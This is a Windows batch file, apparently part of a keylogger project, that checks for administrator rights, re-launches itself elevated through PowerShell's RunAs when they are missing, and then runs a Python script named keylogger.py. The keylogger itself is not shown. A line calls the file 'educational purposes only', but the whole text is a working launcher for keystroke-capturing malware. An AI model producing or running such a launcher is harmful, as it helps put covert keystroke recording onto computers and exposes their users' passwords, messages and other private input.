@echo off
:: Batch file to run keylogger with administrator privileges
:: Educational purposes only

echo ============================================
echo  Keylogger Admin Launcher
echo ============================================
echo.
echo [+] Requesting administrator privileges...
echo.

:: Check for admin rights
net session >nul 2>&1
if %errorLevel% == 0 (
    echo [+] Running with administrator privileges
    echo [+] Starting keylogger...
    echo.
    
    :: Change to script directory
    cd /d "%~dp0"
    
    :: Check if Python is installed
    python --version >nul 2>&1
    if %errorLevel% == 0 (
        echo [+] Python found, launching keylogger...
        python keylogger.py
    ) else (
        :: Try py command
        py --version >nul 2>&1
        if %errorLevel% == 0 (
            echo [+] Python found, launching keylogger...
            py keylogger.py
        ) else (
            echo [ERROR] Python not found!
            echo [!] Please install Python from python.org
            echo.
            pause
            exit /b 1
        )
    )
    
    :: Check if there was an error
    if %errorLevel% NEQ 0 (
        echo.
        echo [ERROR] Keylogger encountered an error!
        echo [!] Check the error message above
        echo.
        pause
    )
    
) else (
    echo [!] Administrator privileges required!
    echo [!] Attempting to elevate privileges...
    echo.
    
    :: Re-launch as administrator
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)

exit /b
